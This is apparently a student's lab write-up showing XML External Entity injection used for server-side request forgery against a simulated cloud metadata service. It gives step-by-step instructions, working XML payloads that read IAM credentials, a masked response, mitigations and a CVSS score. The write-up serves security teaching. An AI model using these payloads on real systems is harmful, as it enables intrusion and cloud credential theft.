# Exploiting XXE to Perform SSRF Attacks

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application is vulnerable to XML External Entity (XXE) Injection in the "Check Stock" functionality. The XML parser processes external entities without proper security restrictions, allowing attackers to force the server to make arbitrary HTTP requests.

This vulnerability can be leveraged to perform a Server-Side Request Forgery (SSRF) attack. In this lab, the vulnerable server has access to a simulated EC2 metadata service hosted at `http://169.254.169.254/`.

By defining an external entity that references the metadata endpoint, an attacker can retrieve sensitive information from the cloud environment, including IAM credentials and secret access keys.

---

## Steps to Exploit

1. Navigate to any product page.
2. Click the **Check Stock** button.
3. Intercept the resulting POST request using Burp Suite.
4. Locate the XML request body.
5. Insert the following DOCTYPE declaration between the XML declaration and the `stockCheck` element:

```xml
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/">
]>
```

6. Replace the `productId` value with the external entity reference:

```xml
&xxe;
```

7. Forward the request and observe the response.
8. Enumerate the metadata service by updating the entity URL until reaching:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

9. Forward the modified request.
10. Observe that the response contains IAM credential information, including the SecretAccessKey.

---

## Proof of Concept
![alt text](image-1.png)


### Initial Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/">
]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

### Final Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

### Server Response

```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "********",
  "SecretAccessKey": "********",
  "Token": "********"
}
```

### Result

The server retrieves and returns sensitive IAM credential information from the internal EC2 metadata service, confirming successful SSRF via XXE.

---

## Impact

- Access to internal network resources not directly reachable by attackers.
- Disclosure of cloud metadata and infrastructure details.
- Exposure of IAM credentials and secret access keys.
- Potential privilege escalation within the cloud environment.
- Unauthorized access to cloud services and resources.
- Increased risk of complete cloud account compromise.

---

## Mitigation / Remediation

1. Disable DTD processing in XML parsers.
2. Disable external entity resolution.
3. Implement secure XML parser configurations.
4. Restrict outbound network access from application servers.
5. Block access to cloud metadata services where not required.
6. Use metadata service protections such as IMDSv2.
7. Perform strict input validation on XML requests.
8. Conduct regular security assessments and penetration testing.

---

## CVSS Score

**CVSS v3.1 Score: 8.6 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple XML payloads are sufficient)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No user action required)

**Scope:** Unchanged (Impact remains within the vulnerable environment)

**Confidentiality Impact:** High (Sensitive cloud credentials may be disclosed)

**Integrity Impact:** Low (Exposed credentials may enable unauthorized actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to XXE Injection, enabling Server-Side Request Forgery against internal services. By abusing the XML parser's external entity functionality, an attacker can access cloud metadata endpoints and retrieve sensitive IAM credentials. This vulnerability presents a significant risk to cloud-hosted environments and should be remediated immediately through secure XML parsing and network access controls.
